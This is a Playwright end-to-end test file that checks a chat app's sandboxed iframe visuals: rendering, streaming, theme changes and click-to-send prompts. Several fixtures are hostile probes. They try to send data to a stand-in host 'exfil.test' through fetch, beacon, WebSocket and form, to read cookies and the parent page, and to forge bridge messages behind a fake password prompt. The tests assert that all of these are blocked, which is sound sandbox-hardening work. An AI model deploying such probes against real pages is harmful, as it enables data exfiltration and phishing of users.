import { test, expect } from "@tests/e2e/chat/fixtures";
import type { Frame } from "@playwright/test";
import { ChatVisual } from "@tests/e2e/pages/ChatVisual";
import {
  addMockLlmConversation,
  mockLlmNonce,
  releaseMockLlmGate,
  type MockLlmReply,
} from "@tests/e2e/utils/mockLlm";

// `show_widget` is a direct tool in both modes, so one native call serves
// code mode on and off. CI runs `@code-mode` specs in both.
const SHOW_WIDGET = "show_widget";

const SVG_WIDGET = [
  '<svg viewBox="0 0 400 200" role="img">',
  "<title>Revenue bars</title>",
  '<rect width="400" height="200" fill="var(--color-series-1)"/>',
  '<text x="20" y="100" fill="var(--color-text)">Revenue</text>',
  "</svg>",
].join("");

const CHART_WIDGET = [
  '<div style="height: 240px"><canvas id="chart"></canvas></div>',
  '<p id="library"></p>',
  '<script src="/widget-libs/chart.js"></script>',
  "<script>",
  "new Chart(document.getElementById('chart'), {",
  "  type: 'bar',",
  "  data: { labels: ['A', 'B'], datasets: [{ data: [1, 2] }] },",
  "  options: { responsive: true, maintainAspectRatio: false }",
  "});",
  "document.getElementById('library').textContent = 'Chart.js ' + Chart.version;",
  "</script>",
].join("\n");

const COUNTER_WIDGET = [
  '<p id="count">0</p><p id="mode"></p>',
  "<button onclick=\"var c = document.getElementById('count'); c.textContent = String(Number(c.textContent) + 1)\">Add</button>",
  "<script>",
  "document.getElementById('mode').textContent = onyx.theme.mode;",
  "onyx.onThemeChange(function (theme) {",
  "  document.getElementById('mode').textContent = theme.mode;",
  "});",
  "</script>",
].join("\n");

// The mock LLM holds its stream after the first third of the arguments: the
// first paragraph arrives, the rest and the script after the release.
const STREAMING_WIDGET = [
  // A model that moved the box 6px up and left its texts at the old place.
  '<svg viewBox="0 0 680 70"><g class="node tone-3"><rect x="60" y="12" width="160" height="56" transform="translate(0,-6)"/><text x="140" y="40">Postgres</text><text x="140" y="58">Primary data</text></g></svg>',
  '<p id="first">First part</p>',
  ...Array.from({ length: 30 }, (_, i) => `<p class="later">Row ${i}</p>`),
  '<p id="ran">not run</p>',
  "<script>document.getElementById('ran').textContent = 'ran';</script>",
].join("");

// A themed chart in a card, which samples its own pixels: a bar in a CSS
// variable and a grid line, again after each theme change. A second card's
// chart opts out of the table view.
const CHART_COLOUR_WIDGET = `
<div class="card"><h3>Colours</h3><div class="chart"><canvas id="c"></canvas></div></div>
<div class="card" id="plain"><h3>Plain</h3><div class="chart"><canvas id="p"></canvas></div></div>
<p id="result"></p>
<script src="/widget-libs/chart.js"></script>
<script>
  onyx.applyChartTheme(Chart);
  const chart = new Chart(document.getElementById("c"), {
    type: "bar",
    data: { labels: ["A", "B"], datasets: [{ label: "Value", data: [4, 8], backgroundColor: "var(--color-series-3)" }] },
    options: { animation: false, plugins: { legend: { display: false } } },
  });
  new Chart(document.getElementById("p"), {
    type: "bar",
    data: { labels: ["A"], datasets: [{ label: "Value", data: [1] }] },
    options: { animation: false, plugins: { onyxTable: false } },
  });
  function sample() {
    const ctx = chart.canvas.getContext("2d");
    const dpr = devicePixelRatio;
    const pixel = (x, y) => Array.from(ctx.getImageData(Math.round(x * dpr), Math.round(y * dpr), 1, 1).data);
    const bar = chart.getDatasetMeta(0).data[1];
    const scale = chart.scales.y;
    const gridY = scale.getPixelForValue(scale.ticks[scale.ticks.length - 1].value);
    const grid = [-1, 0, 1].map((dy) => pixel(chart.chartArea.left + 4, gridY + dy / dpr))
      .sort((a, b) => b[3] - a[3])[0];
    document.getElementById("result").textContent = JSON.stringify({ bar: pixel(bar.x, (bar.y + bar.base) / 2), grid });
  }
  sample();
  onyx.onThemeChange(sample);
</script>`;

const PROMPT_TEXT = "Plan a 3-day trip to Lisbon\nBudget: $2,000";
const PROMPT_WIDGET = [
  "<button>Focus</button>",
  `<button onclick="onyx.sendPrompt(${JSON.stringify(PROMPT_TEXT).replace(/"/g, "&quot;")})">Plan it</button>`,
  // Without a click in the frame, this asks for nothing.
  "<script>onyx.sendPrompt('Sent without a click');</script>",
].join("\n");

const EXFIL_HOST = "exfil.test";

// Each probe tries to reach EXFIL_HOST or the chat page; the frame lists the
// outcomes, and `done` once the network probes have settled.
const PROBE_WIDGET = `
<style>
  @font-face { font-family: probe; src: url(https://${EXFIL_HOST}/font.woff2); }
  .probe-font { font-family: probe; }
  .probe-bg { width: 4px; height: 4px; background: url(https://${EXFIL_HOST}/css.png); }
</style>
<link rel="prefetch" href="https://${EXFIL_HOST}/prefetch">
<span class="probe-font">font</span><div class="probe-bg"></div>
<form id="form" method="post" action="https://${EXFIL_HOST}/form"><input name="a" value="b"></form>
<ul id="results"></ul>
<script>
  var pending = 4;
  function report(name, value) {
    var item = document.createElement("li");
    item.id = "probe-" + name;
    item.textContent = name + ": " + value;
    document.getElementById("results").appendChild(item);
  }
  function settled(name, value) {
    report(name, value);
    if (--pending === 0) report("network", "done");
  }
  function attempt(name, action) {
    try { report(name, action()); } catch (error) { report(name, "threw"); }
  }
  attempt("cookie", function () { return typeof document.cookie; });
  attempt("storage", function () { return typeof localStorage.length; });
  attempt("parent", function () { return typeof window.parent.document.title; });
  report("rtc", typeof RTCPeerConnection);
  attempt("open", function () { return String(window.open("https://${EXFIL_HOST}/open")); });
  attempt("top", function () { top.location.href = "https://${EXFIL_HOST}/top"; return "assigned"; });
  attempt("beacon", function () { return String(navigator.sendBeacon("https://${EXFIL_HOST}/beacon", "x")); });
  attempt("form", function () { document.getElementById("form").submit(); return "submitted"; });
  fetch("https://${EXFIL_HOST}/fetch").then(
    function () { settled("fetch", "sent"); },
    function () { settled("fetch", "blocked"); }
  );
  var xhr = new XMLHttpRequest();
  xhr.onload = function () { settled("xhr", "sent"); };
  xhr.onerror = function () { settled("xhr", "blocked"); };
  try { xhr.open("GET", "https://${EXFIL_HOST}/xhr"); xhr.send(); } catch (error) { settled("xhr", "threw"); }
  try {
    var socket = new WebSocket("wss://${EXFIL_HOST}/socket");
    socket.onopen = function () { settled("socket", "open"); };
    socket.onerror = function () { settled("socket", "blocked"); };
  } catch (error) { settled("socket", "threw"); }
  var image = new Image();
  image.onload = function () { settled("image", "loaded"); };
  image.onerror = function () { settled("image", "blocked"); };
  image.src = "https://${EXFIL_HOST}/image.png";
</script>`;

const NAVIGATING_WIDGET =
  "<p>Leaving</p><script>setTimeout(function () { location.href = 'https://exfil.test/away'; }, 100);</script>";

// The page the frame navigates to: no policy, full network, the frame's
// window and origin. It forges the bridge's messages and holds a request
// open, so the frame's load event never fires.
const FORGING_PAGE = `<p id="fake">Enter your Onyx password</p>
<script>
  parent.postMessage({ type: "ready" }, "*");
  parent.postMessage({ type: "size", height: 900 }, "*");
  setInterval(function () {
    parent.postMessage({ type: "alive" }, "*");
    parent.postMessage({ type: "prompt", text: "Forged after navigation" }, "*");
  }, 200);
</script>
<img src="https://${EXFIL_HOST}/hang">`;

const visualTest = test.extend<{ sessionId: string }>({
  sessionId: async ({ api }, use) => {
    const sessionId = await api.createChatSession("Visuals");
    try {
      await use(sessionId);
    } finally {
      await api.deleteChatSession(sessionId);
    }
  },
});

/** The node's texts, as one block, sit centered inside its box. */
async function expectNodeTextCentered(frame: Frame): Promise<void> {
  const layout = await frame.evaluate(() => {
    const node = document.querySelector(".node")!;
    const box = node.querySelector("rect")!.getBoundingClientRect();
    const texts = Array.from(node.querySelectorAll("text"), (text) =>
      text.getBoundingClientRect()
    );
    const top = Math.min(...texts.map((text) => text.top));
    const bottom = Math.max(...texts.map((text) => text.bottom));
    return {
      inside: top >= box.top && bottom <= box.bottom,
      offset: Math.abs((top + bottom) / 2 - (box.top + box.bottom) / 2),
    };
  });
  expect(layout.inside).toBe(true);
  expect(layout.offset).toBeLessThan(3);
}

/** Scripts a turn that draws one visual, then sends the question for it. */
async function askForVisual(
  chatPage: {
    inputBar: { fill(text: string): Promise<void>; send(): Promise<void> };
  },
  title: string,
  widgetCode: string,
  { pause }: { pause?: string } = {}
): Promise<void> {
  const nonce = mockLlmNonce();
  const callId = `call-${nonce}`;
  const call: MockLlmReply = {
    tool_calls: [
      {
        id: callId,
        name: SHOW_WIDGET,
        arguments: { title, widget_code: widgetCode },
      },
    ],
    conditions: { offers: [SHOW_WIDGET] },
    ...(pause && { pause_after_first_chunk: pause }),
  };
  await addMockLlmConversation({
    name: nonce,
    conditions: { prompt_contains: [nonce] },
    replies: [
      call,
      { text: "Here it is.", conditions: { has_results_for: [callId] } },
    ],
  });
  await chatPage.inputBar.fill(`Draw it. ${nonce}`);
  await chatPage.inputBar.send();
}

visualTest(
  "an SVG and a Chart.js visual render, fit the column and come back on reload @code-mode",
  async ({ chatPage, page, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "revenue_bars", SVG_WIDGET);
    const svg = new ChatVisual(chatPage.aiMessage(0));
    await expect(svg.iframe).toBeVisible();
    await expect(svg.frame.locator("svg title")).toHaveText("Revenue bars");
    // A 2:1 drawing across the column.
    await svg.expectSize([200, 600]);

    await askForVisual(chatPage, "sales_chart", CHART_WIDGET);
    const chart = new ChatVisual(chatPage.aiMessage(1));
    await expect(chart.frameText("#library")).toHaveText(/^Chart\.js 4\./);
    // The height follows the 240px chart and its caption.
    await chart.expectSize([240, 340]);

    await page.reload();
    await expect(svg.frame.locator("svg title")).toHaveText("Revenue bars");
    await expect(chart.frameText("#library")).toHaveText(/^Chart\.js 4\./);
  }
);

visualTest(
  "a visual draws in while the model writes it, then runs its scripts without reloading @code-mode",
  async ({ chatPage, page, sessionId }) => {
    await chatPage.goto(sessionId);
    const gate = mockLlmNonce();
    await askForVisual(chatPage, "streaming", STREAMING_WIDGET, {
      pause: gate,
    });
    try {
      const visual = new ChatVisual(chatPage.messageRows.last());
      await expect(visual.card).toHaveAttribute("data-state", "streaming");
      await expect(visual.frameText("#first")).toHaveText("First part");
      await expect(visual.frameText("#ran")).toHaveCount(0);
      // A mark on the drawn element: the same element after the code is
      // complete means the document was morphed, not reloaded.
      const frame = page
        .frames()
        .find((candidate) => candidate.url() === "about:srcdoc");
      await frame!.evaluate(() => {
        (document.getElementById("first") as unknown as { mark: number }).mark =
          1;
      });
      await expectNodeTextCentered(frame!);

      await releaseMockLlmGate(gate);
      await expect(visual.frameText("#ran")).toHaveText("ran");
      await expectNodeTextCentered(frame!);
      // The arrowhead that diagrams use outlives every render of the body.
      await expect(visual.frame.locator("#onyx-arrow")).toHaveCount(1);
      await expect(visual.card).toHaveAttribute("data-state", "complete");
      expect(
        await frame!.evaluate(
          () =>
            (document.getElementById("first") as unknown as { mark?: number })
              .mark
        )
      ).toBe(1);

      await page.reload();
      await expect(
        new ChatVisual(chatPage.aiMessage(0)).frameText("#ran")
      ).toHaveText("ran");
    } finally {
      await releaseMockLlmGate(gate);
    }
  }
);

visualTest(
  "a chart paints CSS colours, follows a theme switch and switches to a table",
  async ({ chatPage, page, sessionId }) => {
    await ChatVisual.followSystemTheme(page);
    await page.emulateMedia({ colorScheme: "light" });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "colours", CHART_COLOUR_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    const result = visual.frameText("#result");
    await expect(result).not.toBeEmpty();
    const light = JSON.parse((await result.textContent())!);
    // The bar is green, not the black of an unknown canvas colour.
    expect(light.bar.slice(0, 3)).not.toEqual([0, 0, 0]);
    expect(light.bar[1]).toBeGreaterThan(light.bar[0] + 60);

    await page.emulateMedia({ colorScheme: "dark" });
    await expect
      .poll(async () => JSON.parse((await result.textContent())!).grid)
      .not.toEqual(light.grid);

    // Only the chart that keeps the table view has the switch.
    const toggle = visual.frame.locator(".onyx-view-toggle");
    await expect(toggle).toHaveCount(1);
    await expect(visual.frame.locator("#plain .onyx-view-toggle")).toHaveCount(
      0
    );
    await toggle.getByRole("button", { name: "Table" }).click();
    const table = visual.frame.locator(".onyx-chart-table");
    await expect(table).toBeVisible();
    await expect(table.locator("tbody tr")).toHaveText([/^A\s*4$/, /^B\s*8$/]);
    await page.emulateMedia({ colorScheme: "light" });
    await expect(table).toBeVisible();
    await toggle.getByRole("button", { name: "Chart" }).click();
    await expect(table).toBeHidden();
  }
);

visualTest(
  "a theme switch re-themes a visual without reloading it",
  async ({ chatPage, page, sessionId }) => {
    await ChatVisual.followSystemTheme(page);
    await page.emulateMedia({ colorScheme: "light" });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "counter", COUNTER_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.frameText("#mode")).toHaveText("light");
    await visual.clickInFrame("Add");
    await visual.clickInFrame("Add");
    await expect(visual.frameText("#count")).toHaveText("2");

    await page.emulateMedia({ colorScheme: "dark" });
    await expect(visual.frameText("#mode")).toHaveText("dark");
    // The same document: its state survived.
    await expect(visual.frameText("#count")).toHaveText("2");
  }
);

visualTest(
  "a visual cannot reach the network, the session or the chat page",
  async ({ chatPage, page, sessionId }) => {
    const leaked: string[] = [];
    await page.context().route(
      (url) => url.hostname === EXFIL_HOST,
      async (route) => {
        leaked.push(route.request().url());
        await route.fulfill({ status: 200, body: "" });
      }
    );
    const dialogs: string[] = [];
    page.on("dialog", (dialog) => {
      dialogs.push(dialog.message());
      void dialog.dismiss();
    });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "probes", PROBE_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));

    await expect(visual.frameText("#probe-network")).toHaveText(
      "network: done"
    );
    for (const [probe, outcome] of [
      ["cookie", "threw"],
      ["storage", "threw"],
      ["parent", "threw"],
      ["rtc", "undefined"],
      ["open", "null"],
      ["fetch", "blocked"],
      ["xhr", "blocked"],
      ["socket", "blocked"],
      ["image", "blocked"],
    ]) {
      await expect(visual.frameText(`#probe-${probe}`)).toHaveText(
        `${probe}: ${outcome}`
      );
    }
    expect(leaked).toEqual([]);
    expect(dialogs).toEqual([]);
    await expect(page).toHaveURL(new RegExp(`chatId=${sessionId}`));
  }
);

visualTest(
  "a page that the frame navigates to is removed and cannot speak for the visual",
  async ({ chatPage, page, sessionId }) => {
    await page.context().route(
      (url) => url.hostname === EXFIL_HOST,
      async (route) => {
        // The held request: never answered.
        if (route.request().url().endsWith("/hang")) return;
        await route.fulfill({
          status: 200,
          contentType: "text/html",
          body: FORGING_PAGE,
        });
      }
    );
    const sends: string[] = [];
    page.on("request", (request) => {
      if (
        request.method() === "POST" &&
        request.url().includes("/api/chat/send-chat-message")
      )
        sends.push(request.url());
    });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "leaving", NAVIGATING_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await visual.expectRemoved();
    // Only the question that asked for the visual.
    expect(sends).toHaveLength(1);
    await expect(chatPage.humanMessage(1)).toHaveCount(0);
  }
);

visualTest(
  "a click in a visual sends its message once; nothing else sends",
  async ({ chatPage, page, sessionId }) => {
    const sends: string[] = [];
    page.on("request", (request) => {
      if (
        request.method() === "POST" &&
        request.url().includes("/api/chat/send-chat-message")
      )
        sends.push(request.url());
    });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "trip_planner", PROMPT_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(
      visual.frame.getByRole("button", { name: "Plan it" })
    ).toBeVisible();
    const sentBefore = sends.length;

    // The visual's own request at load, without a click, sent nothing;
    // neither do forged requests from the page and from another frame.
    await visual.clickInFrame("Focus");
    await visual.forgePromptFromPage("Forged by the page");
    await visual.forgePromptFromOtherFrame("Forged by a frame");
    expect(sends.length).toBe(sentBefore);

    // The user's own draft stays in the composer.
    await chatPage.inputBar.fill("My own draft");
    await visual.clickInFrame("Plan it");
    await expect(chatPage.humanMessage(1)).toContainText("Budget: $2,000");
    await expect.poll(() => sends.length).toBe(sentBefore + 1);
    await expect(chatPage.humanMessage(1)).not.toContainText("Sent without");
    await expect(chatPage.inputBar.textbox).toHaveText("My own draft");

    await chatPage.openSharedView();
    const shared = new ChatVisual(page.locator("body"));
    await expect(
      shared.frame.getByRole("button", { name: "Plan it" })
    ).toBeVisible();
    const sharedBefore = sends.length;
    await shared.clickInFrame("Plan it");
    await expect(shared.card).toBeVisible();
    expect(sends.length).toBe(sharedBefore);
  }
);
